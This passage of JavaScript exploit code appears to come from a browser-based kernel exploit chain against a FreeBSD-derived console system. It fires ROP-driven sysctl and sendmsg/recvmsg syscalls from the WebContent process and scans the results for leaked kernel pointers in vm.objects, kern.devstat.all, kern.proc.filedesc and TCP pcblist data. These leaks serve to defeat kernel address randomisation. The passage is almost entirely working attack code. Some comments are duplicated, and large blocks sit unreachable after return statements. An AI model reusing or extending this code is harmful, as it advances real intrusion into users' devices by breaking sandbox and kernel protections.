 p12_frame(202, stage.backing + V4_MIB, 2, stage.backing + V4_OID, stage.backing + V4_LEN, stage.backing + V4_NAME, v4_name.length);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('st3-appswap-name'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const v4N2L = stage_view.getUint32(RESULT_OFF, true);
 const v4N2H = stage_view.getUint32(RESULT_OFF + 4, true);
 const v4OidLen = stage_view.getUint32(V4_LEN, true);
 const v4Oid0 = stage_view.getUint32(V4_OID + 0, true);
 const v4Oid1 = stage_view.getUint32(V4_OID + 4, true);
 const v4Oid2 = stage_view.getUint32(V4_OID + 8, true);
 probePost('st3-appswap-name', `name=kern.proc.appswap|rv=0x${hex32(v4N2H)}${hex32(v4N2L)}|len=0x${hex32(v4OidLen)}|oid=0x${hex32(v4Oid0)},0x${hex32(v4Oid1)},0x${hex32(v4Oid2)}`);

 // Direct numeric MIB for APPSWAP: static 14.22 sysctl_oid at 0x8243b2b0
 // is parent kern.proc, oid_number 0x43 (67), name "appswap", handler
 // trampoline 0x80478c70 -> 0x808f61d0. Test write-only handler with a
 // 16-byte header {num_cmd=0, pad, ptr=0}; num_cmd=0 takes the safe early
 // return path.
 const V4_HDR = 0x9480;
 for (let i = 0; i < 16; i += 8) stage_write64(stage_view, V4_HDR + i, 0);
 stage_write32(stage_view, V4_MIB + 0x00, 1);
 stage_write32(stage_view, V4_MIB + 0x04, 14);
 stage_write32(stage_view, V4_MIB + 0x08, 67);
 stage_write32(stage_view, V4_MIB + 0x0c, 0);
 stage_write64(stage_view, V4_LEN, 0);
 p12_frame(202, stage.backing + V4_MIB, 3, 0, stage.backing + V4_LEN, stage.backing + V4_HDR, 16);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('st3-appswap-direct'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const v4DL = stage_view.getUint32(RESULT_OFF, true);
 const v4DH = stage_view.getUint32(RESULT_OFF + 4, true);
 const v4DLen = stage_view.getUint32(V4_LEN, true);
 probePost('st3-appswap-direct', `mib=1,14,67|num_cmd=0|rv=0x${hex32(v4DH)}${hex32(v4DL)}|len=0x${hex32(v4DLen)}`);

 // Cluster-buffer SCM_RIGHTS peek test: 32 fds make the internalized control
 // mbuf a cluster mbuf (CMSG_LEN(256)=272). No normal recv afterwards, to avoid
 // dereferencing corrupted queued file pointers if 14.20 is vulnerable.
 const V2B_CMSG_SEND = 0x10000;
 const V2B_IOV_SEND = 0x100b0;
 const V2B_SEND_DATA = 0x100c0;
 const V2B_MSGHDR_SEND = 0x100e0;
 const V2B_CMSG_RECV = 0x10200;
 const V2B_MSGHDR_RECV = 0x10400;
 const V2B_IOV_RECV = 0x10440;
 const V2B_RECV_DATA = 0x10460;
 let v2bSendL = 0xffffffff, v2bSendH = 0xffffffff;
 let v2bPeekL = 0xffffffff, v2bPeekH = 0xffffffff, v2bClen = 0, v2bLvl = 0, v2bTyp = 0;
 let v2bKp = 0, v2bFF = 0, v2bSample = '', v2bRaw = '';
 if (v2SpOk && v2PipeL === 0 && v2PipeH === 0) {
   for (let i = 0; i < 0xa0; i += 8) stage_write64(stage_view, V2B_CMSG_SEND + i, 0);
   stage_write32(stage_view, V2B_CMSG_SEND + 0, 144);
   stage_write32(stage_view, V2B_CMSG_SEND + 4, 0xffff);
   stage_write32(stage_view, V2B_CMSG_SEND + 8, 1);
   for (let i = 0; i < 32; i++) stage_write32(stage_view, V2B_CMSG_SEND + 16 + i * 4, v2PipeR);
   stage_write32(stage_view, V2B_SEND_DATA, 0x5a);
   stage_write64(stage_view, V2B_IOV_SEND, stage.backing + V2B_SEND_DATA);
   stage_write64(stage_view, V2B_IOV_SEND + 8, 1);
   for (let i = 0; i < 0x40; i += 8) stage_write64(stage_view, V2B_MSGHDR_SEND + i, 0);
   stage_write64(stage_view, V2B_MSGHDR_SEND + 0x10, stage.backing + V2B_IOV_SEND);
   stage_write64(stage_view, V2B_MSGHDR_SEND + 0x18, 1);
   stage_write64(stage_view, V2B_MSGHDR_SEND + 0x20, stage.backing + V2B_CMSG_SEND);
   stage_write32(stage_view, V2B_MSGHDR_SEND + 0x28, 144);
   p12_frame(28, v2Sd0, stage.backing + V2B_MSGHDR_SEND, 0, 0, 0, 0);
   seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
   setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
   probePreWait('st2-sendmsg-big'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
   v2bSendL = stage_view.getUint32(RESULT_OFF, true);
   v2bSendH = stage_view.getUint32(RESULT_OFF + 4, true);
   if (v2bSendH === 0 && v2bSendL === 1) {
     for (let i = 0; i < 0x200; i += 8) stage_write64(stage_view, V2B_CMSG_RECV + i, 0);
     stage_write32(stage_view, V2B_RECV_DATA, 0);
     stage_write64(stage_view, V2B_IOV_RECV, stage.backing + V2B_RECV_DATA);
     stage_write64(stage_view, V2B_IOV_RECV + 8, 4);
     for (let i = 0; i < 0x40; i += 8) stage_write64(stage_view, V2B_MSGHDR_RECV + i, 0);
     stage_write64(stage_view, V2B_MSGHDR_RECV + 0x10, stage.backing + V2B_IOV_RECV);
     stage_write64(stage_view, V2B_MSGHDR_RECV + 0x18, 1);
     stage_write64(stage_view, V2B_MSGHDR_RECV + 0x20, stage.backing + V2B_CMSG_RECV);
     stage_write32(stage_view, V2B_MSGHDR_RECV + 0x28, 512);
     p12_frame(27, v2Sd1, stage.backing + V2B_MSGHDR_RECV, 2, 0, 0, 0);
     seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
     setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
     probePreWait('st2-msgpeek-big'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
     v2bPeekL = stage_view.getUint32(RESULT_OFF, true);
     v2bPeekH = stage_view.getUint32(RESULT_OFF + 4, true);
     v2bClen = stage_view.getUint32(V2B_CMSG_RECV + 0, true);
     v2bLvl = stage_view.getUint32(V2B_CMSG_RECV + 4, true);
     v2bTyp = stage_view.getUint32(V2B_CMSG_RECV + 8, true);
     for (let i = 0; i < 16; i++) v2bRaw += stage_raw[V2B_CMSG_RECV + 16 + i].toString(16).padStart(2, '0');
     const v2bScanEnd = Math.min(v2bClen, 512);
     for (let off = 16; off < v2bScanEnd; off++) if (stage_raw[V2B_CMSG_RECV + off] === 0xff) v2bFF++;
     for (let off = 16; off + 8 <= v2bScanEnd; off += 8) {
       const hi = stage_view.getUint32(V2B_CMSG_RECV + off + 4, true);
       const lo = stage_view.getUint32(V2B_CMSG_RECV + off, true);
       if (hi === 0xffffffff && lo !== 0xffffffff) {
         v2bKp++;
         if (!v2bSample) v2bSample = `0x${hex32(hi)}${hex32(lo)}@0x${off.toString(16)}`;
       }
     }
   }
 }
 probePost('st2-scm-big', `send=0x${hex32(v2bSendH)}${hex32(v2bSendL)}|peek=0x${hex32(v2bPeekH)}${hex32(v2bPeekL)}|clen=0x${hex32(v2bClen)}|lvl=0x${hex32(v2bLvl)}|typ=0x${hex32(v2bTyp)}|ff=0x${hex32(v2bFF)}|kptrs=0x${hex32(v2bKp)}|sample=${v2bSample || '-'}|raw=${v2bRaw || '-'}`);

 const step123Any = (v1Kp > 0) || (v2PeekKp > 0) || (v2bKp > 0) || (v3Kp > 0) || (v3rKp > 0) || (v3aKp > 0) || (v4DL === 0 && v4DH === 0);
 verdict(`STEP1234_DONE|devstat_kp=${v1Kp}|msgpeek_kp=${v2PeekKp}|scmbig_kp=${v2bKp}|scmbig_ff=${v2bFF}|dir_kp=${v3Kp}|root_kp=${v3rKp}|app0_kp=${v3aKp}|appswap_direct=0x${hex32(v4DH)}${hex32(v4DL)}|root_names=${v3rNames.slice(0,80)}`, step123Any ? 'pass' : 'fail');
 return;

 // Probe vm.objects via sysctl name2oid. FreeBSD 11 sysctl_vm_object_list()
 // Probe vm.objects via sysctl name2oid. FreeBSD 11 sysctl_vm_object_list()
 // uses an uninitialized stack struct kinfo_vmobject kvo (only fields set
 // explicitly, _kvo_qspare/_kvo_ispare left as kernel stack bytes) and copies
 // it to userland. This should leak kernel stack pointers if vm sysctls are
 // accessible in WebContent.
 const VO_BUF = 0x10000;
 const VO_CAP = 0x0e000;
 const VO_MIB = 0x1e800;
 const VO_OID = 0x1e900;
 const VO_LEN = 0x1e980;
 const VO_NAME = 0x1ea00;
 const vo_name = 'vm.objects';
 for (let i = 0; i < vo_name.length; i++) stage_raw[VO_NAME + i] = vo_name.charCodeAt(i);
 stage_raw[VO_NAME + vo_name.length] = 0;
 stage_write32(stage_view, VO_MIB + 0x00, 0);
 stage_write32(stage_view, VO_MIB + 0x04, 3);
 stage_write64(stage_view, VO_LEN, 0x80);
 for (let i = 0; i < 0x80; i += 8) stage_write64(stage_view, VO_OID + i, 0);
 p12_frame(202, stage.backing + VO_MIB, 2, stage.backing + VO_OID, stage.backing + VO_LEN, stage.backing + VO_NAME, vo_name.length);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('vmobj-name2oid'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const voN2L = stage_view.getUint32(RESULT_OFF, true), voN2H = stage_view.getUint32(RESULT_OFF + 4, true);
 const voOidLen = stage_view.getUint32(VO_LEN, true);
 probePost('vmobj-name2oid', `rv=0x${hex32(voN2H)}${hex32(voN2L)}|len=0x${hex32(voOidLen)}`);
 if (voN2L !== 0 || voN2H !== 0 || voOidLen < 4 || voOidLen > 0x80) {
   verdict('VMOBJ_NAME2OID_FAIL|rv=0x' + hex32(voN2H) + hex32(voN2L) + '|len=0x' + hex32(voOidLen), 'fail');
   return;
 }
 const voMibCnt = voOidLen / 4;
 stage_write64(stage_view, VO_LEN, 0);
 p12_frame(202, stage.backing + VO_OID, voMibCnt, 0, stage.backing + VO_LEN, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('vmobj-size'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const voSzL = stage_view.getUint32(RESULT_OFF, true), voSzH = stage_view.getUint32(RESULT_OFF + 4, true);
 const voNeed = stage_view.getUint32(VO_LEN, true);
 probePost('vmobj-size', `rv=0x${hex32(voSzH)}${hex32(voSzL)}|need=0x${hex32(voNeed)}`);
 if (voSzL !== 0 || voSzH !== 0 || voNeed === 0) {
   verdict('VMOBJ_SIZE_FAIL|rv=0x' + hex32(voSzH) + hex32(voSzL) + '|need=0x' + hex32(voNeed), 'fail');
   return;
 }
 let voReadCap = voNeed < VO_CAP ? voNeed : VO_CAP;
 voReadCap = (voReadCap + 7) & ~7;
 stage_write64(stage_view, VO_LEN, voReadCap);
 for (let i = 0; i < 0x100; i += 8) stage_write64(stage_view, VO_BUF + i, 0);
 p12_frame(202, stage.backing + VO_OID, voMibCnt, stage.backing + VO_BUF, stage.backing + VO_LEN, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('vmobj-read'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const voRdL = stage_view.getUint32(RESULT_OFF, true), voRdH = stage_view.getUint32(RESULT_OFF + 4, true);
 const voLen = stage_view.getUint32(VO_LEN, true);
 let voKp = 0;
 let voSample = '';
 for (let i = 0; i + 8 <= voReadCap; i += 8) {
   const hi = stage_view.getUint32(VO_BUF + i + 4, true);
   const lo = stage_view.getUint32(VO_BUF + i, true);
   if (hi === 0xffffffff) {
     if (voKp < 0xffffffff) voKp++;
     if (!voSample) voSample = '0x' + hex32(hi) + hex32(lo);
   }
 }
 let voRaw = '';
 for (let i = 0; i < 16; i++) voRaw += stage_raw[VO_BUF + i].toString(16).padStart(2, '0');
 probePost('vmobj-read', `rv=0x${hex32(voRdH)}${hex32(voRdL)}|len=0x${hex32(voLen)}|kptrs=0x${hex32(voKp)}|raw=${voRaw}|sample=${voSample || '-'}`);
 if (voKp > 0) verdict('VMOBJ_LEAK_OK|kptrs=0x' + hex32(voKp) + '|len=0x' + hex32(voLen) + '|rv=0x' + hex32(voRdH) + hex32(voRdL) + '|sample=' + voSample, 'pass');
 else verdict('VMOBJ_NONE|rv=0x' + hex32(voRdH) + hex32(voRdL) + '|len=0x' + hex32(voLen) + '|kptrs=0x' + hex32(voKp), 'fail');
 return;

 // Small-buffer kern.devstat.all probe: cap oldlen to 0x800 so a long/cyclic
    // Small-buffer kern.devstat.all probe: cap oldlen to 0x800 so a long/cyclic
    // devstat list cannot make the handler loop/copy indefinitely. Even if the
    // syscall returns ENOMEM, the copied prefix contains dev_links/id pointers.
    const DV_BUF = 0x10000;
    const DV_MIB = 0x1e800;
    const DV_OID = 0x1e900;
    const DV_LEN = 0x1e980;
    const DV_NAME = 0x1ea00;
    const dv_name = 'kern.devstat.all';
    for (let i = 0; i < dv_name.length; i++) stage_raw[DV_NAME + i] = dv_name.charCodeAt(i);
    stage_raw[DV_NAME + dv_name.length] = 0;
    stage_write32(stage_view, DV_MIB + 0x00, 0);
    stage_write32(stage_view, DV_MIB + 0x04, 3);
    stage_write64(stage_view, DV_LEN, 0x80);
    for (let i = 0; i < 0x80; i += 8) stage_write64(stage_view, DV_OID + i, 0);
    p12_frame(202, stage.backing + DV_MIB, 2, stage.backing + DV_OID, stage.backing + DV_LEN, stage.backing + DV_NAME, dv_name.length);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('devstat2-name2oid'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const dvN2L = stage_view.getUint32(RESULT_OFF, true), dvN2H = stage_view.getUint32(RESULT_OFF + 4, true);
    const dvOidLen = stage_view.getUint32(DV_LEN, true);
    probePost('devstat2-name2oid', `rv=0x${hex32(dvN2H)}${hex32(dvN2L)}|len=0x${hex32(dvOidLen)}`);
    if (dvN2L !== 0 || dvN2H !== 0 || dvOidLen < 8 || dvOidLen > 0x60 || (dvOidLen & 3) !== 0) {
      verdict('DEVSTAT2_NAME2OID_FAIL|rv=0x' + hex32(dvN2H) + hex32(dvN2L) + '|len=0x' + hex32(dvOidLen), 'fail');
      return;
    }
    const dvMibCnt = dvOidLen / 4;
    stage_write64(stage_view, DV_LEN, 0x800);
    for (let i = 0; i < 0x100; i += 8) stage_write64(stage_view, DV_BUF + i, 0);
    p12_frame(202, stage.backing + DV_OID, dvMibCnt, stage.backing + DV_BUF, stage.backing + DV_LEN, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('devstat2-read'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const dvRdL = stage_view.getUint32(RESULT_OFF, true), dvRdH = stage_view.getUint32(RESULT_OFF + 4, true);
    const dvLen = stage_view.getUint32(DV_LEN, true);
    let dvKp = 0, dvRaw = '', dvSample = '';
    for (let i = 8; i + 8 <= 0x800; i += 8) {
      const lo = stage_view.getUint32(DV_BUF + i, true);
      const hi = stage_view.getUint32(DV_BUF + i + 4, true);
      if ((hi !== 0 || lo !== 0) && !dvRaw) dvRaw = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
      if (hi >= 0xffff8000) {
        dvKp++;
        if (!dvSample) dvSample = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
      }
    }
    probePost('devstat2-read', `rv=0x${hex32(dvRdH)}${hex32(dvRdL)}|len=0x${hex32(dvLen)}|kptrs=0x${hex32(dvKp)}|raw=${dvRaw || 'zero'}|sample=${dvSample || '-'}`);
    if (dvKp > 0) verdict('DEVSTAT2_LEAK_OK|kptrs=0x' + hex32(dvKp) + '|rv=0x' + hex32(dvRdH) + hex32(dvRdL) + '|sample=' + dvSample, 'pass');
    else verdict('DEVSTAT2_NONE|rv=0x' + hex32(dvRdH) + hex32(dvRdL) + '|len=0x' + hex32(dvLen) + '|kptrs=0x' + hex32(dvKp), 'fail');
    return;

    // Probe kern.proc.filedesc (MIB from name2oid + own pid). kinfo_file records
    // Probe kern.proc.filedesc (MIB from name2oid + own pid). kinfo_file records
    // include kf_pipe_addr/kf_pipe_peer (or socket so_pcb) kernel pointers.
    const FD_BUF = 0x10000;
    const FD_CAP = 0x0e000;
    const FD_MIB = 0x1e800;
    const FD_OID = 0x1e900;
    const FD_LEN = 0x1e980;
    const FD_NAME = 0x1ea00;
    const FD_FDS = 0x1eb00;
    p12_frame(687, stage.backing + FD_FDS, 0, 0, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('filedesc-pipe'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const fdPipeL = stage_view.getUint32(RESULT_OFF, true), fdPipeH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('filedesc-pipe', `rv=0x${hex32(fdPipeH)}${hex32(fdPipeL)}|fds=0x${hex32(stage_view.getUint32(FD_FDS + 4, true))}${hex32(stage_view.getUint32(FD_FDS, true))}`);

    const fd_name = 'kern.proc.filedesc';
    for (let i = 0; i < fd_name.length; i++) stage_raw[FD_NAME + i] = fd_name.charCodeAt(i);
    stage_raw[FD_NAME + fd_name.length] = 0;
    stage_write32(stage_view, FD_MIB + 0x00, 0);
    stage_write32(stage_view, FD_MIB + 0x04, 3);
    stage_write64(stage_view, FD_LEN, 0x80);
    for (let i = 0; i < 0x80; i += 8) stage_write64(stage_view, FD_OID + i, 0);
    p12_frame(202, stage.backing + FD_MIB, 2, stage.backing + FD_OID, stage.backing + FD_LEN, stage.backing + FD_NAME, fd_name.length);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('filedesc-name2oid'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const fdN2L = stage_view.getUint32(RESULT_OFF, true), fdN2H = stage_view.getUint32(RESULT_OFF + 4, true);
    const fdOidLen = stage_view.getUint32(FD_LEN, true);
    probePost('filedesc-name2oid', `rv=0x${hex32(fdN2H)}${hex32(fdN2L)}|len=0x${hex32(fdOidLen)}`);
    if (fdN2L !== 0 || fdN2H !== 0 || fdOidLen < 8 || fdOidLen > 0x60 || (fdOidLen & 3) !== 0) {
      verdict('FILEDESC_NAME2OID_FAIL|rv=0x' + hex32(fdN2H) + hex32(fdN2L) + '|len=0x' + hex32(fdOidLen), 'fail');
      return;
    }
    p12_frame(20, 0, 0, 0, 0, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('filedesc-getpid'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const fdPid = stage_view.getUint32(RESULT_OFF, true);
    stage_write32(stage_view, FD_OID + fdOidLen, fdPid);
    const fdMibCnt = fdOidLen / 4 + 1;
    stage_write64(stage_view, FD_LEN, 0);
    p12_frame(202, stage.backing + FD_OID, fdMibCnt, 0, stage.backing + FD_LEN, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('filedesc-size'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const fdSzL = stage_view.getUint32(RESULT_OFF, true), fdSzH = stage_view.getUint32(RESULT_OFF + 4, true);
    const fdNeed = stage_view.getUint32(FD_LEN, true);
    probePost('filedesc-size', `rv=0x${hex32(fdSzH)}${hex32(fdSzL)}|pid=0x${hex32(fdPid)}|need=0x${hex32(fdNeed)}`);
    if (fdSzL !== 0 || fdSzH !== 0 || fdNeed === 0 || fdNeed > FD_CAP) {
      verdict('FILEDESC_SIZE_FAIL|rv=0x' + hex32(fdSzH) + hex32(fdSzL) + '|need=0x' + hex32(fdNeed), 'fail');
      return;
    }
    stage_write64(stage_view, FD_LEN, FD_CAP);
    for (let i = 0; i < 0x100; i += 8) stage_write64(stage_view, FD_BUF + i, 0);
    p12_frame(202, stage.backing + FD_OID, fdMibCnt, stage.backing + FD_BUF, stage.backing + FD_LEN, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('filedesc-read'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const fdRdL = stage_view.getUint32(RESULT_OFF, true), fdRdH = stage_view.getUint32(RESULT_OFF + 4, true);
    const fdLen = stage_view.getUint32(FD_LEN, true);
    let fdKp = 0, fdRaw = '', fdSample = '';
    if (fdRdL === 0 && fdRdH === 0) {
      const max = Math.min(fdLen, FD_CAP);
      for (let i = 0; i + 8 <= max; i += 8) {
        const lo = stage_view.getUint32(FD_BUF + i, true);
        const hi = stage_view.getUint32(FD_BUF + i + 4, true);
        if ((hi !== 0 || lo !== 0) && !fdRaw) fdRaw = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
        if (hi >= 0xffff8000) {
          fdKp++;
          if (!fdSample) fdSample = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
        }
      }
    }
    probePost('filedesc-read', `rv=0x${hex32(fdRdH)}${hex32(fdRdL)}|len=0x${hex32(fdLen)}|kptrs=0x${hex32(fdKp)}|raw=${fdRaw || 'zero'}|sample=${fdSample || '-'}`);
    if (fdRdL === 0 && fdRdH === 0 && fdKp > 0) verdict('FILEDESC_LEAK_OK|kptrs=0x' + hex32(fdKp) + '|len=0x' + hex32(fdLen) + '|sample=' + fdSample, 'pass');
    else verdict('FILEDESC_NONE|rv=0x' + hex32(fdRdH) + hex32(fdRdL) + '|len=0x' + hex32(fdLen) + '|kptrs=0x' + hex32(fdKp), 'fail');
    return;

    // Direct numeric MIB {CTL_NET=4, PF_INET=2, IPPROTO_TCP=6, TCPCTL_PCBLIST=11}.
    // Direct numeric MIB {CTL_NET=4, PF_INET=2, IPPROTO_TCP=6, TCPCTL_PCBLIST=11}.
    // name2oid on net.* failed, so test the numeric OID path directly.
    const NM_BUF = 0x10000;
    const NM_CAP = 0x0e000;
    const NM_MIB = 0x1e800;
    const NM_LEN = 0x1e980;
    stage_write32(stage_view, NM_MIB + 0x00, 4);
    stage_write32(stage_view, NM_MIB + 0x04, 2);
    stage_write32(stage_view, NM_MIB + 0x08, 6);
    stage_write32(stage_view, NM_MIB + 0x0c, 11);
    stage_write64(stage_view, NM_LEN, 0);
    p12_frame(202, stage.backing + NM_MIB, 4, 0, stage.backing + NM_LEN, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('net-tcp-size'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const nmSzL = stage_view.getUint32(RESULT_OFF, true), nmSzH = stage_view.getUint32(RESULT_OFF + 4, true);
    const nmNeed = stage_view.getUint32(NM_LEN, true);
    probePost('net-tcp-size', `rv=0x${hex32(nmSzH)}${hex32(nmSzL)}|need=0x${hex32(nmNeed)}`);
    if (nmSzL !== 0 || nmSzH !== 0 || nmNeed === 0 || nmNeed > NM_CAP) {
      verdict('NETPCB_SIZE_FAIL|rv=0x' + hex32(nmSzH) + hex32(nmSzL) + '|need=0x' + hex32(nmNeed), 'fail');
      return;
    }
    stage_write64(stage_view, NM_LEN, NM_CAP);
    for (let i = 0; i < 0x100; i += 8) stage_write64(stage_view, NM_BUF + i, 0);
    p12_frame(202, stage.backing + NM_MIB, 4, stage.backing + NM_BUF, stage.backing + NM_LEN, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('net-tcp-read'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const nmRdL = stage_view.getUint32(RESULT_OFF, true), nmRdH = stage_view.getUint32(RESULT_OFF + 4, true);
    const nmLen = stage_view.getUint32(NM_LEN, true);
    let nmKp = 0, nmRaw = '', nmSample = '';
    if (nmRdL === 0 && nmRdH === 0) {
      const max = Math.min(nmLen, NM_CAP);
      for (let i = 0; i + 8 <= max; i += 8) {
        const lo = stage_view.getUint32(NM_BUF + i, true);
        const hi = stage_view.getUint32(NM_BUF + i + 4, true);
        if ((hi !== 0 || lo !== 0) && !nmRaw) nmRaw = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
        if (hi >= 0xffff8000) {
          nmKp++;
          if (!nmSample) nmSample = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
        }
      }
    }
    probePost('net-tcp-read', `rv=0x${hex32(nmRdH)}${hex32(nmRdL)}|len=0x${hex32(nmLen)}|kptrs=0x${hex32(nmKp)}|raw=${nmRaw || 'zero'}|sample=${nmSample || '-'}`);
    if (nmRdL === 0 && nmRdH === 0 && nmKp > 0) verdict('NETPCB_LEAK_OK|kptrs=0x' + hex32(nmKp) + '|len=0x' + hex32(nmLen) + '|sample=' + nmSample, 'pass');
    else verdict('NETPCB_NONE|rv=0x' + hex32(nmRdH) + hex32(nmRdL) + '|len=0x' + hex32(nmLen) + '|kptrs=0x' + hex32(nmKp), 'fail');
    return;

    // Probe net.inet.tcp.pcblist via sysctl name2oid. tcp_pcblist() copies raw
    // Probe net.inet.tcp.pcblist via sysctl name2oid. tcp_pcblist() copies raw
    // struct inpcb/xtcpcb records into userland; these contain kernel pointers.
    const TP_BUF = 0x10000;
    const TP_CAP = 0x0e000;
    const TP_MIB = 0x1e800;
    const TP_OID = 0x1e900;
    const TP_LEN = 0x1e980;
    const TP_NAME = 0x1ea00;
    const tp_name = 'net.inet.tcp.pcblist';
    for (let i = 0; i < tp_name.length; i++) stage_raw[TP_NAME + i] = tp_name.charCodeAt(i);
    stage_raw[TP_NAME + tp_name.length] = 0;
    stage_write32(stage_view, TP_MIB + 0x00, 0);
    stage_write32(stage_view, TP_MIB + 0x04, 3);
    stage_write64(stage_view, TP_LEN, 0x80);
    for (let i = 0; i < 0x80; i += 8) stage_write64(stage_view, TP_OID + i, 0);
    p12_frame(202, stage.backing + TP_MIB, 2, stage.backing + TP_OID, stage.backing + TP_LEN, stage.backing + TP_NAME, tp_name.length);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('tcp-name2oid'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const tpN2L = stage_view.getUint32(RESULT_OFF, true), tpN2H = stage_view.getUint32(RESULT_OFF + 4, true);
    const tpOidLen = stage_view.getUint32(TP_LEN, true);
    probePost('tcp-name2oid', `rv=0x${hex32(tpN2H)}${hex32(tpN2L)}|len=0x${hex32(tpOidLen)}`);
    if (tpN2L !== 0 || tpN2H !== 0 || tpOidLen < 8 || (tpOidLen & 3) !== 0) {
      verdict('TCPPCB_NAME2OID_FAIL|rv=0x' + hex32(tpN2H) + hex32(tpN2L) + '|len=0x' + hex32(tpOidLen), 'fail');
      return;
    }
    const tpMibCnt = tpOidLen / 4;
    stage_write64(stage_view, TP_LEN, 0);
    p12_frame(202, stage.backing + TP_OID, tpMibCnt, 0, stage.backing + TP_LEN, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('tcp-size'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const tpSzL = stage_view.getUint32(RESULT_OFF, true), tpSzH = stage_view.getUint32(RESULT_OFF + 4, true);
    const tpNeed = stage_view.getUint32(TP_LEN, true);
    probePost('tcp-size', `rv=0x${hex32(tpSzH)}${hex32(tpSzL)}|need=0x${hex32(tpNeed)}`);
    if (tpSzL !== 0 || tpSzH !== 0 || tpNeed === 0 || tpNeed > TP_CAP) {
      verdict('TCPPCB_SIZE_FAIL|rv=0x' + hex32(tpSzH) + hex32(tpSzL) + '|need=0x' + hex32(tpNeed), 'fail');
      return;
    }
    stage_write64(stage_view, TP_LEN, TP_CAP);
    for (let i = 0; i < 0x100; i += 8) stage_write64(stage_view, TP_BUF + i, 0);
    p12_frame(202, stage.backing + TP_OID, tpMibCnt, stage.backing + TP_BUF, stage.backing + TP_LEN, 0, 0);
    seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('tcp-read'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const tpRdL = stage_view.getUint32(RESULT_OFF, true), tpRdH = stage_view.getUint32(RESULT_OFF + 4, true);
    const tpLen = stage_view.getUint32(TP_LEN, true);
    let tpKp = 0, tpRaw = '', tpSample = '';
    if (tpRdL === 0 && tpRdH === 0) {
      const max = Math.min(tpLen, TP_CAP);
      for (let i = 0; i + 8 <= max; i += 8) {
        const lo = stage_view.getUint32(TP_BUF + i, true);
        const hi = stage_view.getUint32(TP_BUF + i + 4, true);
        if ((hi !== 0 || lo !== 0) && !tpRaw) tpRaw = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
        if (hi >= 0xffff8000) {
          tpKp++;
          if (!tpSample) tpSample = `0x${hex32(hi)}${hex32(lo)}@0x${i.toString(16)}`;
        }
      }
    }
